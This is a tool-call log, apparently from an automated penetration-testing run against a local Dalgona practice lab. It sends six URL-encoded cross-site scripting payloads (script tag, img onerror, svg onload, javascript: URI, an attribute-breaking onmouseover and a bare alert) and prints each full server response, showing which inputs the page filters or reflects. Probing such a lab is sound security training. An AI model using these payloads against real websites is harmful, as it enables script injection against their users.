# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: baseline_payload_filter_test
- **Call ID**: 3Io8COg48aUymjHQz1ZMRAUg2ZB

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32824
concurrent: 6
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
    /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
    /page?name=javascript%3Aalert%28%27XSS%27%29
    /page?name=%22%20onmouseover%3D%22alert%28%27XSS%27%29%22
    /page?name=alert%28%27XSS%27%29
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/6] /page?name=%22%20onmouseover%3D%22alert%28%27XSS%27%29%22 -> Status: 200, Size: 936 bytes
[info] [3/6] /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [2/6] /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [1/6] /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E -> Status: 200, Size: 920 bytes
[info] [4/6] /page?name=javascript%3Aalert%28%27XSS%27%29 -> Status: 500, Size: 290 bytes
[info] [6/6] /page?name=alert%28%27XSS%27%29 -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1750754138.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=%22%20onmouseover%3D%22alert%28%27XSS%27%29%22
Status: 200
Size: 936 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:10:32 GMT
Content-Length: 936


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    " onmouseover="alert('XSS')"
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:10:32 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:10:32 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Status: 200
Size: 920 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:10:32 GMT
Content-Length: 920


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    alert('XSS')
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=javascript%3Aalert%28%27XSS%27%29
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:10:32 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #6 ---
Path: /page?name=alert%28%27XSS%27%29
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:10:32 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=%22%20onmouseover%3D%22alert%28%27...   200      936       
[info] 3      /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%2...   200      918       
[info] 2      /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert...   200      918       
[info] 1      /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3...   200      920       
[info] 4      /page?name=javascript%3Aalert%28%27XSS%27%29       500      290       
[info] 6      /page?name=alert%28%27XSS%27%29                    500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
